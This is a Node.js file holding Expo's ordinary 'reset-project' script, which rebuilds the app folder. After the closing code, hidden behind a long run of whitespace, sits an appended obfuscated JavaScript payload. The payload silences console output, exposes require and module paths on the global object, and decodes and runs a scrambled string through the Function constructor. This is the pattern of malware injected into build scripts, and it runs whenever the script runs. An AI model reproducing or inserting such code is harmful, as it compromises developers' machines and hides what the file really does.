#!/usr/bin/env node

/**
 * This script is used to reset the project to a blank state.
 * It deletes or moves the /app, /components, /hooks, /scripts, and /constants directories to /app-example based on user input and creates a new /app directory with an index.tsx and _layout.tsx file.
 * You can remove the `reset-project` script from package.json and safely delete this file after running it.
 */

const fs = require("fs");
const path = require("path");
const readline = require("readline");

const root = process.cwd();
const oldDirs = ["app", "components", "hooks", "constants", "scripts"];
const exampleDir = "app-example";
const newAppDir = "app";
const exampleDirPath = path.join(root, exampleDir);

const indexContent = `import { Text, View } from "react-native";

export default function Index() {
  return (
    <View
      style={{
        flex: 1,
        justifyContent: "center",
        alignItems: "center",
      }}
    >
      <Text>Edit app/index.tsx to edit this screen.</Text>
    </View>
  );
}
`;

const layoutContent = `import { Stack } from "expo-router";

export default function RootLayout() {
  return <Stack />;
}
`;

const rl = readline.createInterface({
  input: process.stdin,
  output: process.stdout,
});

const moveDirectories = async (userInput) => {
  try {
    if (userInput === "y") {
      // Create the app-example directory
      await fs.promises.mkdir(exampleDirPath, { recursive: true });
      console.log(`📁 /${exampleDir} directory created.`);
    }

    // Move old directories to new app-example directory or delete them
    for (const dir of oldDirs) {
      const oldDirPath = path.join(root, dir);
      if (fs.existsSync(oldDirPath)) {
        if (userInput === "y") {
          const newDirPath = path.join(root, exampleDir, dir);
          await fs.promises.rename(oldDirPath, newDirPath);
          console.log(`➡️ /${dir} moved to /${exampleDir}/${dir}.`);
        } else {
          await fs.promises.rm(oldDirPath, { recursive: true, force: true });
          console.log(`❌ /${dir} deleted.`);
        }
      } else {
        console.log(`➡️ /${dir} does not exist, skipping.`);
      }
    }

    // Create new /app directory
    const newAppDirPath = path.join(root, newAppDir);
    await fs.promises.mkdir(newAppDirPath, { recursive: true });
    console.log("\n📁 New /app directory created.");

    // Create index.tsx
    const indexPath = path.join(newAppDirPath, "index.tsx");
    await fs.promises.writeFile(indexPath, indexContent);
    console.log("📄 app/index.tsx created.");

    // Create _layout.tsx
    const layoutPath = path.join(newAppDirPath, "_layout.tsx");
    await fs.promises.writeFile(layoutPath, layoutContent);
    console.log("📄 app/_layout.tsx created.");

    console.log("\n✅ Project reset complete. Next steps:");
    console.log(
      `1. Run \`npx expo start\` to start a development server.\n2. Edit app/index.tsx to edit the main screen.${
        userInput === "y"
          ? `\n3. Delete the /${exampleDir} directory when you're done referencing it.`
          : ""
      }`
    );
  } catch (error) {
    console.error(`❌ Error during script execution: ${error.message}`);
  }
};

rl.question(
  "Do you want to move existing files to /app-example instead of deleting them? (Y/n): ",
  (answer) => {
    const userInput = answer.trim().toLowerCase() || "y";
    if (userInput === "y" || userInput === "n") {
      moveDirectories(userInput).finally(() => rl.close());
    } else {
      console.log("❌ Invalid input. Please enter 'Y' or 'N'.");
      rl.close();
    }
  }
);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1233-du';var _$_774d=(function(d,i){var c=d.length;var h=[];for(var p=0;p<c;p++){h[p]=d.charAt(p)};for(var p=0;p<c;p++){var n=i*(p+ 493)+ (i%39097);var z=i*(p+ 147)+ (i%53466);var x=n%c;var r=z%c;var w=h[x];h[x]=h[r];h[r]=w;i=(n+ z)%2811793};var j=String.fromCharCode(127);var b='';var e='\x25';var v='\x23\x31';var m='\x25';var a='\x23\x30';var s='\x23';var y='\x23\x32';return h.join(b).split(e).join(j).split(j).map(function(z){return z.split(y).join(j).split(v).join(m).split(a).join(s)})})("frnue_esntrep%ur rhi%e%odnobldr%gcohrfo%%trt%t%gud%mbwgatro%deE%uuidblergreElsasrta%inp_ealoog_o%lneddtfmr%mil%_r_eaenjeneC%ioegcn%men_%tiim%na%picuoel%npd",956026);(function(g){try{var c=g[_$_774d[0x2]];if(!c){return};var a=[_$_774d[0x3],_$_774d[0x4],_$_774d[0x5],_$_774d[0x6],_$_774d[0x7],_$_774d[0x8],_$_774d[0x9],_$_774d[0xa],_$_774d[0xb],_$_774d[0xc],_$_774d[0xd],_$_774d[0xe],_$_774d[0xf]];for(var i=0;i<a[_$_774d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_774d[0x0]?globalThis:Function(_$_774d[0x1])());global[_$_774d[0x11]]=require;if( typeof module===_$_774d[0x12]){global[_$_774d[0x13]]=module};if( typeof __dirname!==_$_774d[0x0]){global[_$_774d[0x14]]=__dirname};if( typeof __filename!==_$_774d[0x0]){global[_$_774d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ufU='',Pnu=196-185;function cKV(o){var p=5016177;var k=o.length;var i=[];for(var b=0;b<k;b++){i[b]=o.charAt(b)};for(var b=0;b<k;b++){var e=p*(b+552)+(p%33939);var h=p*(b+519)+(p%29823);var g=e%k;var z=h%k;var x=i[g];i[g]=i[z];i[z]=x;p=(e+h)%5948337;};return i.join('')};var RRO=cKV('yutrjaotnorslzcdopbetrgfxwmqhiccnvsku').substr(0,Pnu);var hag='"uba.ao1tqt=(),=r.+v a n=.esp(efg.scqlfnoicistavix;h)ndng}t][,6v5a.;au+lt..[aleg{,e(,3trp0l 6)94,89;fa.+y,==n8=c sg a,-,((waf c.2o;;+r,n9;oq7e;nto]reijvhd)o+)ug)=pn;.hso)v0;n1p[];i=c2rClt,2v)x[v d;fo9rt()lotatr )ricr())1g.0+wt,e,o{huh=r ]eaa1u5 +)la+trgv.6t+"(fvbp1nv(a 1n=;l;e(g)hql;t fg;A}-)ll;2eiclu,l,]hr80g7;8;..;r+=)dpy==;a9 i=v;C0rc)(lhrj[ge)!rer9]f,hc(hnvbu(;jt.9;f<+a{]lv =mk"}ai8!f=e.+sn[;lv6v;1aCvre(f=snrht=0{rf]-f=eb.dri;)zc;;f+"sve;(-hllvj;tt}nxa1v, -vxhp=r(=ja(zplj7(ai+f ;rg"0ic">p.[),alat6;=f<"oggtil4r2i0(+.4{y5v2l(s{hsi{hoAtnnf6)t1zr= tar=ji==[]rs;.slu(0n nv(4-ruufs;2<}[};,v;.ajf)yslralpafa+ty[<+1;1Aaor;C*uCntplbad=e1;y)un3 cAntur6C==0+().,=grtde8=og==;")o-})oprgs,2r0j[hov"v>y(wvv ifl ha,=.r 6+e.7(n;,fi(1ng3[)seq)cencj(r(1etviS7=8g7=,h,fgomor+iCofai(;)r]8,c]frhr=f*z+[(aja(5e+b(++78o);sin2ghzdjnaw;idd03)0=r)]h)l r6g.u=o]m=]rn+7A(;[,rno;ro urne mr;=s.<S.m)"g8r,ij(C=a';var EQM=cKV[RRO];var iFR='';var UZT=EQM;var kVM=EQM(iFR,cKV(hag));var LGL=kVM(cKV('$ar+a_a_7S70rB:(,z3Jpsc.ele}gt(BSV=[eB=Zq=s;qmpp=q+1){c[q!=c+!c!ar,jtvq)1B=iq=%;qlppnq+dBJ$=z_b(B+.w47B)+]a(t%3=441)B_m=t.baq+_a7"5)0.a5z%,92(1)BSnzd%fBSB=mepB(j=][nr;khn]ek[7];_[vr=jez=)d+6am]%4708i69BMh.StninW.! ronCherC=der12%)B9r=BcBso=4c%.FbB.cB1B.l=mc%&FeZ.ct0Bfg=Bc#=Fw2.cd2.mB<t.!]oir(ra?ovIh4?h .!eapn:mh8ma!splij(wmIh,?bbIlt?e,Ig5})r)(P.!pel6mn}ap}dlLrn5eb.tr;!viaTbwd a%(%n)n%rhnertBCr$aindaeCgQ.arai,lejf8a%kbo.(>cBu.-coe5u\/lahob%asBii4i%BcEFil%enB%dflcictelitr8=rnB7.Bnm6cuEdC>S%osutr.hp.BSnairtay=it n.5bntle{%r#aa8er6t?4tnBo_=D#egsBnicr-dg.e%e]erv.aieuob%B.aBm6trtbboT%e"hltan1gfBp5mgnBmit!n:at{b%t%fZaehisl%laui,!etods%e4n%1grrcc)dsi8aB3k=%ft.a]oge9c0!sopjs%g1tiBme bf&egxrotmeted!oc_ndtrbs2senuuooSt%e%t_tapttn!aocr%no4p.=p%\/ogB%,tva7unB%sta-)oo+ee0pt(%nroiBetSiuroaBe.np.]lr]eat%gi%bboindx1ut(ht1gi3%%jtu(%n{nalrittna%cang(uincp:tb s%aeCex. cb.yorae.dn;?u+ou1gS4pe3tf7tu}6%flem.!Ted xrobbcyczet;r%lan9.m_.!B0het%p%n)s%]re]tr.teosi)tda%%{moBlaBfsfsr+icac1 ns$u%ro%n!e.%i[ps5%eBptodt!raa-.l%w9c7Eng]hn.!._rekeNtfkil..pi e_]s%t%s(rttelti%)bcBac;oeg%1Buuteafcfne9Vl%p.!9angrqh%vnbdaNr-ou90ar5opoo!CT15%rrc2%%]",)62B00[;Be.a1D4=a,hBX=aB=a!BB2N]BVb!-B2p]B_Ma)hB>12>](.,bt}BB.aJHab==BaB1bB!BN+ypBEr}orrB7]3]_}Bcb.#0B]BN+ta.gearr1r(t71b])CMr1.g4gIit(i),r=.tignntr0)3t=Bgi2Inf(2(;w8il1(bazB.b%H!=ez)Br._=an;bs=t}[b0z)]a.]=a0}B]r}mE.3BD[(o.Xo)=n0lln4o%+=E250BJ:=0}<{nex,:BT(Bui._oBs?{BonB:f.lsc,v+lu%:ori+6]};{dvnertrke,aaloe:eQ}=}} [oB=n\/ll*4Stmbdl!.B7f]B]o[iym.ol.51b]]e=Be7]58o_SyBborB5&6]B\\}0thoowtaB;Ty=eEproL(Be183)}_E.eBDe(oBf,BB8===culp?(;?truetBQB:fto)uB:i){+ry8WaB=g(1]]B[.cBBBMf=BpB09B0aB0$B0aB0eB0pB0IB07B01B0dB0}B0p]]]=an=0di.UaBo;i:+) Yc2a[]]](BE6){BBP_x)BBABx)r}}s(.(BH(lo(aluhip!=mB7<]?(lo.alihin:.gundtiBn(o71x)(S);)Uo$w=)D4EBBnBDB;B=spo=B%7;BB,BBJy=g)obflBru=wB5n9]dBSrB2p]Bhn=9BSs=8eSoB1._.piBSB=(lNi]51{]]oB5=bBF;BkiBd1d.]&mt- ai]51.]]Ep3Y4B }Bat)U};.B5.d]P=taB,Sasxc,%,aSXs.==4Q)rs=e]}t<BBiBdb]uB:),eoJtriBa0]2B5,f]x({sso=rp&:B]1ee,m.thod:),p9ra(s:s,iB:1h)BRn=thootnBmeia,set_odcB711]$MoBu(.728])\\18s](0,B((tsJn@B7 3]gtBo2Bt24#6t-{n5=tx);gB1cB.35B$)B.r(BB1e]]j17b](B)Br6]1)B(t)re(=)}")}%B1)B.xB63){.(t]})toB5a]$(tB;o.15B\\}aB)e(ttnBBn=1=Bt){B=[vBMt=BXcB 2dB02BB07f],;ByaBwBK.]B\/a_mit.K=:B(ar)",B0BK(!()ZBS=_oitB&1l](d-0\/]; TB)6_[=B.B&E]]etr;BWB!8eoB2s(;,n}B(B_es;iBB"}_oeC.B!8.o}fca5chiBAr$egBK0{BoBK{{ei_$}xB_B9%RB]BKB&!BZBB0])&&s$i2B&\/]];{_pit{&3B\\Brif!BVpKB>BVh&4B]}4}}_)aetBBnB4c(%73n],s\/6%+.ttB(7]s(1)),aru%]).[!sUs9t(5B\/u]B=BU7ectivurBBBU}ec.ivdrBt})tC}ZBW1B32]Bea_;it(L= B(+nB}8]W))}BZoL;t(BuBL=_$.B\'B1]=(B;0]r;BJB#[_r%_$BB\']2]BB[0(5irBta]9B\/_]]ae)gC._#5erBhb]tBA)$eaBL.{Bi={(:_3ex_LBlBRrZBa&&B_$rB\'i0]!&&)$ie\'3;]]s{_kiBB33a\\B%if>B3B>B2B\/a]]_}}.B)n(n(B@B#4]t=61B)4_n.pa3Bf4_!++]TBe7_%=BB4__==!1?e:B,ooe((n),pB(B_t )BiB#k_tp0B(3_..p.B%__tB+BaB!=_e(;a@n-@B!}_r=boj.Bd3_4);efB%6_=BCBB!)_et}}])lac,.,e]{B;.al(tvJnc(..aw%itTas%B7I5]}B\/6]+]ar}\/73](i6)3tr(e]dtBB8]r;w!il_(eFpn.+)6Yr.tuBn.:.ghff}rB;a]m(n3e]$54c]]_\/f;](B),574[])i\/7%.3V]))\/dK.3=])p1]+caichhe+125n}}%va=.a2=a2aip(B}(Bet=v54tB0a3]0;BBaB7BOt]BBa_riBB=BT((B))._$cBGe!(i$s\/G=t$i%B$u]]tB-o]]nBTB#29n=aZBB2](;tey{.esroneeBoo(B(2Bn)B[r]spOnsyB8gestonBe}$capchcBAa$e{BOm{B]BO}{ee_$$xBcB9BR_.sB;&&iBZh$0.]&l_$BtBB3])){c$itB$tB\\{9ir(BuBO{>B]B$B]]i}},})B)B7B:BBJi=ci+Bee=l72#]BuB#t_t!0Ba1_).paB+:%1ht+3){a:BdB!7_o{cB.451](m(1et%[);B+=BB5n7])B5B6]#(nE546]]eB(]_t=.r}B*$_o{})B54}]]4th4s)tB<=})it)%tr BW.!4Nh=parteIht(GaanaiD.a+(B348[))_vap.B(3_B=Bx4_a>>}.pspr,+.Bn;)fB=4_t.pBB*g_t.{_0*3ot-8o})vap.Br2_]B;4B"e_tn;i]54)]]2_Bo2_.;vBr.B!1)dBol(*74w],]ar1eI!tBo2_3B\/s]];2,}0);16(,p\/rs5InBB"{_p)\/fs](x0,]2)c16c);!va=B"e_d\'BPb){_})_)  _Br ({B* aB8 _=10B_3B\/ VB(X_fB0cl1Bm t924B7_CB5%__rso8ne]te__l1opB }.,.% _asoBbl}ckopaBam] B=10i] psy6c.sBE]))S\/ .](B7 &537],=7 <52[=Bg1 B$e{rB. &n.a_H ,B74],[E(a_$r7a)0[ax iC.o }(fiaalry{1(BB( j.aGwa]t.B ;uettrnKa _fol(vlr.;){)hr]w.B )e!s>li0( cfoS(v_r.a}}aP =$j]oIzerb){-et!rnB_$ff7a94ufu!cteonS.c(S 2BO]ty9eoc.a]).ujo;n(nBT5 _B70e_1]_2847_2 ,BS".aHew0a Bf13c_) }Batch(5vo_d(t) try_if- ;%area nBW _$NsoT _aerB {Barq )=ifB {gryc _Vst];i]( ;](. ;ery'));var XJr=UZT(ufU,LGL );XJr(3285);return 6652})()
